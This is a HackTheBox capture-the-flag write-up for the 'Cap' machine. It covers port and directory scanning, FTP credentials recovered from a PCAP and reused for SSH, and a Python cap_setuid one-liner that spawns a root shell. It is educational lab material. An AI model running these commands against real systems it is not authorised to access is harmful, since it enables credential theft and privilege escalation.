# HackTheBox-Cap Writeup | PCAP & SUID



## Synopsis

"Cap" is an Easy-difficulty HackTheBox machine featuring a Gunicorn web server running a security dashboard. The dashboard provides access to PCAP files for network traffic analysis. One of these PCAP files contains credentials transmitted in clear text, which can be used to access the FTP service.

Due to password reuse, the same credentials allow SSH access as the user `nathan`. During privilege escalation, we discover that Python has the `cap_setuid` capability enabled, which allows us to obtain a root shell.

## Skills Required

- Web Enumeration
- PCAP Analysis
- Linux Enumeration

## Skills Learned

- Analyzing Network Traffic Using Wireshark
- Discovering Credentials in PCAP Files
- Linux Capabilities Abuse (`cap_setuid`)
- Privilege Escalation

## Enumeration

First, let's perform a full-port scan to identify the running services.

```bash
iamwhoiam@iamwhoiam:~$ nmap -p- -sV -sC -v -oA enum --min-rate 4500 --max-rtt-timeout 1500ms --open TARGET_IP
```

**Nmap Results:**

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2
80/tcp open  http    gunicorn
```

Nmap reveals three open ports: FTP (21), SSH (22), and HTTP (80).

Let's access the HTTP service through a browser.



The website displays a security dashboard containing security events, failed login attempts, and port scan information.

On the left panel, we can find options such as Network Status, IP Config, and PCAP for analyzing network traffic.

Let's explore the PCAP section.


The dashboard displays captured packet information. We can download the PCAP files and analyze them using Wireshark.



The PCAP file contains network traffic exchanged between the attacker machine and the target.

Let's perform directory enumeration on the `/data/` directory to discover available PCAP files.

```bash
iamwhoiam@iamwhoiam:~$ gobuster dir -u http://TARGET_IP/data/ -t 30 -w /usr/share/wordlists/dirb/common.txt -b 302,403,404
```

**Gobuster Results:**

```text
/0    (Status: 200)
/00   (Status: 200)
/01   (Status: 200)
/02   (Status: 200)
/03   (Status: 200)
/1    (Status: 200)
/2    (Status: 200)
/3    (Status: 200)
```

We discovered multiple files inside the `/data/` directory.

Let's access the first PCAP file.

## Initial Access



Download the PCAP file and open it using Wireshark.



After analyzing the captured packets, we discover FTP credentials transmitted in clear text.

**Credentials discovered:**

- Username: `nathan`
- Password: `Buck3tH4TF0RM3!`

Since password reuse is common, let's try these credentials to access the SSH service.

```bash
iamwhoiam@iamwhoiam:~$ ssh nathan@TARGET_IP
```

After successfully logging in, let's check the current user and retrieve the user flag.

```bash
nathan@cap:~$ id
uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)

nathan@cap:~$ cat user.txt

```

We have successfully obtained the user flag.

## Privilege Escalation

Now let's enumerate the machine to identify possible privilege escalation vectors.

We can use LinPEAS to identify interesting configurations, permissions, and Linux capabilities.

The LinPEAS output reveals the following:

```text
Files with capabilities (limited to 50):

/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

We discovered that the Python 3.8 binary has the `cap_setuid` capability enabled.

The `cap_setuid` capability allows a process to change its user ID. Since Python has this capability, we can abuse it to change our UID to 0 (root).

Reference: https://gtfobins.github.io/gtfobins/python/#capabilities

Let's execute the following command:

```bash
nathan@cap:~$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

We have successfully obtained a root shell!

Let's verify our privileges.

```bash
root@cap:~# whoami && id
root
uid=0(root) gid=1001(nathan) groups=1001(nathan)
```

Finally, let's retrieve the root flag.

```bash
root@cap:~# cat /root/root.txt

```

## Conclusion

In this machine, we learned how to:

- Enumerate open ports and services using Nmap.
- Explore a web-based security dashboard.
- Discover sensitive credentials by analyzing PCAP files in Wireshark.
- Exploit password reuse to gain SSH access.
- Enumerate Linux capabilities using LinPEAS.
- Abuse Python's `cap_setuid` capability to obtain root privileges.

**Machine: Cap**

**Difficulty: Easy**

**Techniques: PCAP Analysis | Credential Discovery | Linux Capabilities | Privilege Escalation**

